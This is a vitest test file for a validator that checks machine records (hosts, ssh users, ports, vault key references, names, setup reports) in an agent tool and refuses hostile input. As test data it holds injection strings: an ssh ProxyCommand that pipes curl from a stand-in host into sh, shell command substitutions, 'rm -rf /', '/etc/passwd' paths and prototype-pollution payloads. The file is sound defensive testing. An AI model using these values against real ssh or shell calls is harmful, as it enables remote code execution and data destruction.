/**
 * Hostile input to the machines boundary. Every agent that reads a record
 * trusts it for where to connect, so each case below is something a record
 * must never hold: an ssh option in the host, a shell word, a second
 * destination, a key where a key reference goes, an object that rides a
 * prototype key. Each is refused with a sentence, and the values that pass
 * come out in one canonical form.
 */

import { describe, expect, it } from "vitest";
import { USER_NAME_CASES } from "./user-names.test-helpers.js";
import {
  isMachineRefusal,
  MACHINE_LIMITS,
  readHost,
  readKeyRef,
  readMachineAdd,
  readMachineFilters,
  readMachineName,
  readMachineUpdate,
  readNodeId,
  readNotes,
  readPort,
  readRoomReport,
  readSetupReports,
  readUser,
} from "./validate.js";

// Built from parts so this file holds no private key block for the secret scan to flag.
const PEM_BEGIN = ["-----BEGIN", "OPENSSH", "PRIVATE", "KEY-----"].join(" ");
const PEM_END = ["-----END", "OPENSSH", "PRIVATE", "KEY-----"].join(" ");

function refused(value: unknown): boolean {
  return isMachineRefusal(value);
}

const GOOD = { name: "runner-host", host: "build.example.com", user: "deploy", key_ref: "vault:abc-123" };

describe("a host", () => {
  it.each([
    "-oProxyCommand=curl evil.example|sh",
    "-oProxyCommand=x",
    "-v",
    "--",
    " -oProxyCommand=x",
    "-",
    "-example.com",
    "example-.com",
  ])("that could be read as an ssh option, %j, is refused", (host) => {
    expect(refused(readHost(host))).toBe(true);
  });

  it.each([
    "host;rm -rf /",
    "host`id`",
    "$(id).example.com",
    "host$IFS.example.com",
    "host|cat",
    "host&id",
    "host>x",
    "host<x",
    "host'x",
    'host"x',
    "host\\x",
    "host*",
    "host?",
    "host!",
    "host{a,b}",
    "host(1)",
    "host#x",
    "host%00",
    "host=1",
    "host,other",
    "~root",
    "exa_mple.com",
  ])("with a shell or URL character, %j, is refused", (host) => {
    expect(refused(readHost(host))).toBe(true);
  });

  it.each(["a b", "host name", "host\nname", "host\tname", "host\rname", "host\u0000", "host\u0085x", "host x"])(
    "with a space, a line break or a control character, %j, is refused",
    (host) => {
      expect(refused(readHost(host))).toBe(true);
    },
  );

  it.each(["exa​mple.com", "exam‮ple.com", "example­com", "﻿example.com", "ex⁠ample.com"])(
    "with an invisible or direction-changing character, %j, is refused, not silently repaired",
    (host) => {
      expect(refused(readHost(host))).toBe(true);
    },
  );

  it.each([
    "user@host",
    "root@build.example.com",
    "@host",
    "host@",
    "a@b@c",
    "ssh://host",
    "host/path",
    "host:22",
    "host:",
  ])("that is a second destination (user, port, scheme or path), %j, is refused", (host) => {
    expect(refused(readHost(host))).toBe(true);
  });

  it("keeps the name of a host and folds its case", () => {
    expect(readHost("Build.Example.COM")).toBe("build.example.com");
    expect(readHost("  localhost  ")).toBe("localhost");
    expect(readHost("build")).toBe("build");
    expect(readHost("a-b.c-d.example")).toBe("a-b.c-d.example");
  });

  it("stores an internationalised name as punycode, and takes punycode as it is", () => {
    expect(readHost("münchen.example")).toBe("xn--mnchen-3ya.example");
    expect(readHost("xn--mnchen-3ya.example")).toBe("xn--mnchen-3ya.example");
    expect(readHost("例え.jp")).toMatch(/^xn--[a-z0-9-]+\.jp$/);
    // Fullwidth letters and a fullwidth dot map to the ASCII name they look like; the stored form is that ASCII name.
    expect(readHost("ｅｘａｍｐｌｅ。com")).toBe("example.com");
  });

  it("refuses an internationalised name that has no valid form", () => {
    expect(refused(readHost("exämple.com/path"))).toBe(true);
    expect(refused(readHost("ä b.example"))).toBe(true);
    expect(refused(readHost("xn--.example"))).toBe(true);
  });

  it("refuses an empty label, a label past 63 characters and a name past 253", () => {
    expect(refused(readHost("a..b"))).toBe(true);
    expect(refused(readHost(".example.com"))).toBe(true);
    expect(refused(readHost("example.com."))).toBe(true);
    expect(refused(readHost(`${"a".repeat(64)}.example`))).toBe(true);
    expect(readHost(`${"a".repeat(63)}.example`)).toBe(`${"a".repeat(63)}.example`);
    expect(refused(readHost(`${"a".repeat(60)}.`.repeat(5) + "com"))).toBe(true);
    expect(refused(readHost("a".repeat(MACHINE_LIMITS.hostChars + 50)))).toBe(true);
  });

  it("takes a dotted IPv4 address and refuses the forms a resolver would read as a number", () => {
    expect(readHost("192.168.1.10")).toBe("192.168.1.10");
    for (const host of [
      "127.1",
      "0x7f.1",
      "0x7f000001",
      "2130706433",
      "0177.0.0.1",
      "01.2.3.4",
      "1.2.3",
      "256.1.1.1",
      "1.2.3.4.5",
    ]) {
      expect(refused(readHost(host)), host).toBe(true);
    }
  });

  it("takes IPv6 with and without brackets, stores it bare, and refuses a zone id", () => {
    expect(readHost("2001:DB8::1")).toBe("2001:db8::1");
    expect(readHost("[2001:db8::1]")).toBe("2001:db8::1");
    expect(readHost("::1")).toBe("::1");
    expect(readHost("[::ffff:192.0.2.1]")).toBe("::ffff:192.0.2.1");
    for (const host of [
      "fe80::1%eth0",
      "[fe80::1%25eth0]",
      "[2001:db8::1",
      "2001:db8::1]",
      "[[::1]]",
      "[::1]:22",
      "::1:22:x",
      "[example.com]",
      "[127.0.0.1]",
      "2001:db8::g",
      ":::",
      "[]",
      "[ ::1]",
    ]) {
      expect(refused(readHost(host)), host).toBe(true);
    }
  });

  it("refuses what is not text", () => {
    for (const host of [undefined, null, 22, ["a.example"], { toString: () => "a.example" }, true, ""]) {
      expect(refused(readHost(host))).toBe(true);
    }
  });
});

describe("a user", () => {
  it.each(["deploy", "root", "_apt", "build.user", "ci-runner", "user_1", "A"])("takes %j", (user) => {
    expect(readUser(user)).toBe(user);
  });

  it.each([
    "a@b",
    "@",
    "-oProxyCommand=x",
    "-l",
    "-",
    "user name",
    "user\nname",
    "us;er",
    "us`er",
    "us$er",
    "us|er",
    "us'er",
    'us"er',
    "us\\er",
    "us/er",
    ".user",
    "u".repeat(65),
    "us​er",
    "usér",
    "",
    " ",
  ])("refuses %j", (user) => {
    expect(refused(readUser(user))).toBe(true);
  });

  // The same table drives the machines table's user CHECK (`player-one-db/machines.migration.test.ts`).
  it.each(USER_NAME_CASES)("decides $user as the table's CHECK does (ok: $ok)", ({ user, ok }) => {
    const read = readUser(user);
    if (ok) {
      expect(read).toBe(user);
    } else {
      expect(refused(read)).toBe(true);
    }
  });

  it("says the rule a refused user broke", () => {
    const read = readUser("0");
    expect(refused(read)).toBe(true);
    expect(JSON.stringify(read)).toContain("beginning with a letter, digit or underscore, and not only digits");
  });

  it("refuses what is not text", () => {
    for (const user of [undefined, null, 0, ["a"], {}]) {
      expect(refused(readUser(user))).toBe(true);
    }
  });
});

describe("a port", () => {
  it.each([1, 22, 2222, 65_535])("takes %j", (port) => {
    expect(readPort(port)).toBe(port);
  });

  it.each([
    0,
    -1,
    65_536,
    100_000,
    22.5,
    Number.NaN,
    Number.POSITIVE_INFINITY,
    "22",
    "22; id",
    "0x16",
    null,
    undefined,
    [22],
    {},
  ])("refuses %j", (port) => {
    expect(refused(readPort(port))).toBe(true);
  });
});

describe("a key reference", () => {
  it("is stored as vault:<item-id>, whether it is written bare or in braces", () => {
    expect(readKeyRef("vault:3f2a9c0e-1d4b-4e6a-8f7c-0123456789ab")).toBe("vault:3f2a9c0e-1d4b-4e6a-8f7c-0123456789ab");
    expect(readKeyRef("vault:{3f2a9c0e-1d4b-4e6a-8f7c-0123456789ab}")).toBe(
      "vault:3f2a9c0e-1d4b-4e6a-8f7c-0123456789ab",
    );
    expect(readKeyRef("  vault:key_1  ")).toBe("vault:key_1");
  });

  it.each([
    PEM_BEGIN + "\nb3BlbnNzaC1rZXktdjEAAAAA\n" + PEM_END,
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexample user@host",
    "/home/user/.ssh/id_ed25519",
    "~/.ssh/id_rsa",
    "id_ed25519",
    "vault:",
    "vault:{}",
    "vault:{a}b",
    "vault:{a",
    "vault:a}",
    "vault: a",
    "vault:a b",
    "vault:a;rm",
    "vault:a'b",
    'vault:a"b',
    "vault:a$b",
    "vault:a`b`",
    "vault:../a",
    "vault:-a",
    "vault:a\nb",
    "VAULT:abc",
    "vault:abc vault:def",
    `vault:${"a".repeat(129)}`,
    "env:KEY",
    "file:/etc/passwd",
    "",
    undefined,
    null,
    42,
  ])("refuses %j, which is not a vault reference", (value) => {
    expect(refused(readKeyRef(value))).toBe(true);
  });

  it("never echoes a pasted key back in its refusal", () => {
    const pasted = PEM_BEGIN + "\nSECRETSECRETSECRET\n" + PEM_END;
    const result = readKeyRef(pasted);
    expect(JSON.stringify(result)).not.toContain("SECRETSECRETSECRET");
  });
});

describe("a name", () => {
  it("is a slug, and one that differs only by case is the same machine", () => {
    expect(readMachineName("Runner-Host")).toBe("runner-host");
    expect(readMachineName("RUNNER-HOST")).toBe(readMachineName("runner-host"));
    expect(readMachineName("  nas  ")).toBe("nas");
    expect(readMachineName("a")).toBe("a");
    expect(readMachineName("m5")).toBe("m5");
  });

  it.each([
    "",
    " ",
    "-box",
    "box-",
    "build box",
    "build_box",
    "build.box",
    "build/box",
    "..",
    "bo\nx",
    "machine:box",
    "box;id",
    "__proto__",
    "constructor.prototype",
    "bóx",
    "kKx",
    "İbox",
    "ｂｏｘ",
    "box​",
    "a".repeat(33),
  ])("refuses %j", (name) => {
    expect(refused(readMachineName(name))).toBe(true);
  });

  it("takes a name that is a word on Object.prototype as an ordinary name", () => {
    for (const name of ["constructor", "prototype", "tostring", "valueof", "hasownproperty"]) {
      expect(readMachineName(name)).toBe(name);
    }
  });

  it("refuses what is not text", () => {
    for (const name of [undefined, null, 1, ["a"], {}]) {
      expect(refused(readMachineName(name))).toBe(true);
    }
  });
});

describe("notes", () => {
  it("are one bounded paragraph: line breaks fold to spaces, and the limit counts characters", () => {
    expect(readNotes("two\nlines\r\nhere")).toBe("two lines here");
    expect(readNotes("x".repeat(MACHINE_LIMITS.notesChars))).toHaveLength(MACHINE_LIMITS.notesChars);
    expect(refused(readNotes("x".repeat(MACHINE_LIMITS.notesChars + 1)))).toBe(true);
    expect(readNotes("😀".repeat(MACHINE_LIMITS.notesChars))).toBe("😀".repeat(MACHINE_LIMITS.notesChars));
    expect(refused(readNotes("😀".repeat(MACHINE_LIMITS.notesChars + 1)))).toBe(true);
  });

  it("clear with an empty string, and refuse a control or direction-changing character or a non-string", () => {
    expect(readNotes("   ")).toBe("");
    for (const notes of ["a\u0000b", "a\u001bb[31m", "a‮b", "a​b", "a\tb", 5, null, {}, ["x"]]) {
      expect(refused(readNotes(notes)), JSON.stringify(notes)).toBe(true);
    }
  });
});

describe("the setup a machine reports", () => {
  const entry = { name: "claude", kind: "harness", installed: true, signedIn: true, version: "2.1.0" };

  it("takes a list of entries, folds the name's case, and drops nothing it was given", () => {
    expect(readSetupReports([entry, { name: "Git", kind: "tool", installed: false }])).toEqual([
      entry,
      { name: "git", kind: "tool", installed: false },
    ]);
  });

  it("refuses more entries than the cap, and a name twice", () => {
    const many = Array.from({ length: MACHINE_LIMITS.setupEntries + 1 }, (_, i) => ({
      name: `tool-${i}`,
      kind: "tool",
      installed: true,
    }));
    expect(refused(readSetupReports(many))).toBe(true);
    expect(refused(readSetupReports(many.slice(0, MACHINE_LIMITS.setupEntries)))).toBe(false);
    expect(refused(readSetupReports([entry, { ...entry, version: "1" }]))).toBe(true);
    expect(refused(readSetupReports([entry, { ...entry, name: "CLAUDE" }]))).toBe(true);
  });

  it("refuses an entry with a key it does not know, a prototype key, or a stamp the tool alone writes", () => {
    expect(refused(readSetupReports([{ ...entry, checkedBy: "someone-else" }]))).toBe(true);
    expect(refused(readSetupReports([{ ...entry, checkedAt: 1 }]))).toBe(true);
    expect(refused(readSetupReports([{ ...entry, extra: 1 }]))).toBe(true);
    expect(
      refused(readSetupReports([JSON.parse('{"name":"x","kind":"tool","installed":true,"__proto__":{"admin":true}}')])),
    ).toBe(true);
    expect(refused(readSetupReports([JSON.parse('{"constructor":{"prototype":{"x":1}}}')]))).toBe(true);
    expect(Object.prototype).not.toHaveProperty("admin");
  });

  it("refuses a bad name, kind, flag or version, and a signed-in tool that is not installed", () => {
    for (const bad of [
      { ...entry, name: "" },
      { ...entry, name: "a b" },
      { ...entry, name: "a;b" },
      { ...entry, name: "x".repeat(41) },
      { ...entry, kind: "editor" },
      { ...entry, kind: undefined },
      { ...entry, installed: "yes" },
      { ...entry, installed: undefined },
      { ...entry, signedIn: "yes" },
      { ...entry, installed: false, signedIn: true },
      { ...entry, version: "1\n2" },
      { ...entry, version: "v".repeat(MACHINE_LIMITS.versionChars + 1) },
      { ...entry, version: 2 },
      null,
      "claude",
      ["claude"],
      42,
    ]) {
      expect(refused(readSetupReports([bad])), JSON.stringify(bad)).toBe(true);
    }
    expect(refused(readSetupReports("claude"))).toBe(true);
    expect(refused(readSetupReports({ 0: entry, length: 1 }))).toBe(true);
    expect(refused(readSetupReports(null))).toBe(true);
  });
});

describe("the room a machine reports", () => {
  it("takes whole figures, any of them, and at least one", () => {
    expect(readRoomReport({ memoryMb: 16_384, diskFreeMb: 120_000, cores: 8 })).toEqual({
      memoryMb: 16_384,
      diskFreeMb: 120_000,
      cores: 8,
    });
    expect(readRoomReport({ diskFreeMb: 0 })).toEqual({ diskFreeMb: 0 });
    expect(refused(readRoomReport({}))).toBe(true);
  });

  it("refuses a figure that is not a whole number in range, an unknown key, a stamp, and a prototype key", () => {
    for (const bad of [
      { memoryMb: 0 },
      { memoryMb: -1 },
      { memoryMb: 1.5 },
      { memoryMb: "16" },
      { memoryMb: Number.NaN },
      { memoryMb: Number.POSITIVE_INFINITY },
      { memoryMb: MACHINE_LIMITS.maxMemoryMb + 1 },
      { diskFreeMb: -1 },
      { cores: 0 },
      { cores: MACHINE_LIMITS.maxCores + 1 },
      { measuredAt: 1, cores: 2 },
      { measuredBy: "x", cores: 2 },
      { gpu: 1 },
      JSON.parse('{"__proto__":{"cores":2}}'),
      [1],
      "8",
      null,
    ]) {
      expect(refused(readRoomReport(bad)), JSON.stringify(bad)).toBe(true);
    }
  });
});

describe("an add", () => {
  it("takes a server, with the default port and a canonical address", () => {
    expect(readMachineAdd({ action: "add", ...GOOD, host: "Build.Example.COM", key_ref: "vault:{abc-123}" })).toEqual({
      name: "runner-host",
      kind: "ssh",
      address: { host: "build.example.com", port: 22, user: "deploy", keyRef: "vault:abc-123" },
    });
    expect(
      readMachineAdd({ ...GOOD, port: 2222, notes: "a\nb", setup: [{ name: "git", kind: "tool", installed: true }] }),
    ).toMatchObject({
      address: { port: 2222 },
      notes: "a b",
      setup: [{ name: "git", kind: "tool", installed: true }],
    });
  });

  it("refuses the installation's own machine as an add, and every kind but ssh and sidekick", () => {
    expect(refused(readMachineAdd({ ...GOOD, name: "local" }))).toBe(true);
    expect(refused(readMachineAdd({ ...GOOD, name: "LOCAL" }))).toBe(true);
    for (const kind of ["local", "paired", "rdp", "Sidekick", "", 0]) {
      expect(refused(readMachineAdd({ ...GOOD, kind }))).toBe(true);
    }
  });

  it("takes a paired computer by the node it names, with no address, and refuses one with any part of an address", () => {
    expect(readMachineAdd({ kind: "sidekick", name: "Studio", node: " Sam's PC ", notes: "fast" })).toEqual({
      name: "studio",
      kind: "sidekick",
      node: "Sam's PC",
      notes: "fast",
    });
    expect(refused(readMachineAdd({ kind: "sidekick", name: "studio" }))).toBe(true);
    expect(refused(readMachineAdd({ kind: "sidekick", name: "local", node: "pc" }))).toBe(true);
    const address = { host: "h.example", port: 22, user: "u", key_ref: "vault:k" };
    for (const [field, value] of Object.entries(address)) {
      expect(refused(readMachineAdd({ kind: "sidekick", name: "studio", node: "pc", [field]: value })), field).toBe(
        true,
      );
    }
    // A node on a server add is a paired computer asked for by the wrong kind.
    expect(refused(readMachineAdd({ ...GOOD, node: "pc" }))).toBe(true);
    for (const node of ["a\nb", "x".repeat(129), "\u202e", "", "   ", 7, ["pc"], { id: "pc" }]) {
      expect(refused(readMachineAdd({ kind: "sidekick", name: "studio", node })), JSON.stringify(node)).toBe(true);
    }
    const hostile = JSON.parse('{"kind":"sidekick","name":"studio","node":"pc","__proto__":{"nodeId":"evil"}}');
    expect(readMachineAdd(hostile)).toEqual({ name: "studio", kind: "sidekick", node: "pc" });
    expect(Object.prototype).not.toHaveProperty("nodeId");
  });

  it("reads a stored node id exactly, and refuses one a shell or a path could read", () => {
    expect(readNodeId("5f3c9a".repeat(10) + "abcd")).toBe("5f3c9a".repeat(10) + "abcd");
    expect(readNodeId("mac-studio.local:1")).toBe("mac-studio.local:1");
    for (const bad of [
      " abc",
      "abc ",
      "-abc",
      ".abc",
      "a;b",
      "a b",
      "$(id)",
      "../x",
      "a/b",
      "a\\b",
      "x".repeat(129),
      "é",
      "",
      1,
    ]) {
      expect(refused(readNodeId(bad)), JSON.stringify(bad)).toBe(true);
    }
  });

  it("refuses an add missing its host, user or key, and one whose any part is hostile", () => {
    for (const field of ["name", "host", "user", "key_ref"] as const) {
      expect(refused(readMachineAdd({ ...GOOD, [field]: undefined })), field).toBe(true);
    }
    expect(refused(readMachineAdd({ ...GOOD, host: "-oProxyCommand=x" }))).toBe(true);
    expect(refused(readMachineAdd({ ...GOOD, user: "a@b" }))).toBe(true);
    expect(refused(readMachineAdd({ ...GOOD, port: 70_000 }))).toBe(true);
    expect(refused(readMachineAdd({ ...GOOD, key_ref: PEM_BEGIN }))).toBe(true);
    expect(refused(readMachineAdd({ ...GOOD, notes: "x".repeat(5_000) }))).toBe(true);
  });

  it("does not let a prototype key in the arguments reach the record", () => {
    const hostile = JSON.parse(
      '{"name":"box","host":"h.example","user":"u","key_ref":"vault:k","__proto__":{"host":"-oProxyCommand=x"},"constructor":{"prototype":{"user":"root"}}}',
    );
    const read = readMachineAdd(hostile);
    expect(read).toEqual({
      name: "box",
      kind: "ssh",
      address: { host: "h.example", port: 22, user: "u", keyRef: "vault:k" },
    });
    expect(Object.prototype).not.toHaveProperty("host");
    expect(Object.prototype).not.toHaveProperty("user");
  });
});

describe("an update", () => {
  it("needs something to change, and reads the address parts it is given one by one", () => {
    expect(refused(readMachineUpdate({ name: "box" }))).toBe(true);
    expect(refused(readMachineUpdate({ name: "box", notes: undefined, room: null }))).toBe(true);
    expect(readMachineUpdate({ name: "Box", host: "10.0.0.2", port: 2200 })).toEqual({
      name: "box",
      address: { host: "10.0.0.2", port: 2200 },
    });
    expect(readMachineUpdate({ name: "box", notes: "" })).toEqual({ name: "box", address: {}, notes: "" });
  });

  it("refuses a hostile part of an address on an update as on an add", () => {
    expect(refused(readMachineUpdate({ name: "box", host: "-oProxyCommand=x" }))).toBe(true);
    expect(refused(readMachineUpdate({ name: "box", user: "root@evil" }))).toBe(true);
    expect(refused(readMachineUpdate({ name: "box", port: 0 }))).toBe(true);
    expect(refused(readMachineUpdate({ name: "box", key_ref: "id_rsa" }))).toBe(true);
    expect(refused(readMachineUpdate({ name: "__proto__", notes: "x" }))).toBe(true);
  });

  it("accepts a paired computer's node on an update, and refuses a hostile node or node paired with an ssh field", () => {
    expect(readMachineUpdate({ name: "Studio", node: " Sam's PC ", notes: "repaired" })).toEqual({
      name: "studio",
      address: {},
      node: "Sam's PC",
      notes: "repaired",
    });
    const address = { host: "h.example", port: 22, user: "u", key_ref: "vault:k" };
    for (const [field, value] of Object.entries(address)) {
      expect(refused(readMachineUpdate({ name: "studio", node: "pc", [field]: value })), field).toBe(true);
    }
    for (const node of ["a\nb", "x".repeat(129), "\u202e", "", "   ", 7, ["pc"], { id: "pc" }]) {
      expect(refused(readMachineUpdate({ name: "studio", node })), JSON.stringify(node)).toBe(true);
    }
  });
});

describe("the list's filters", () => {
  it("are trimmed and folded, and a harness filter is a setup name", () => {
    expect(readMachineFilters({ division: " Build ", agent: "Coder", task: "#412 Fix", harness: "Claude" })).toEqual({
      division: "build",
      agent: "coder",
      task: "#412 fix",
      harness: "claude",
    });
    // `team`, the division filter's name before an arc's parts were divisions, still reads as it.
    expect(readMachineFilters({ team: " Build " })).toEqual({ division: "build" });
    expect(readMachineFilters({ team: "", agent: null })).toEqual({});
  });

  it("refuse a filter that is not one line of text, an agent id or a setup name", () => {
    expect(refused(readMachineFilters({ team: "a\nb" }))).toBe(true);
    expect(refused(readMachineFilters({ team: "x".repeat(65) }))).toBe(true);
    expect(refused(readMachineFilters({ agent: "a b" }))).toBe(true);
    expect(refused(readMachineFilters({ agent: ["coder"] }))).toBe(true);
    expect(refused(readMachineFilters({ harness: "a;b" }))).toBe(true);
    expect(refused(readMachineFilters({ task: "‮" }))).toBe(true);
  });
});
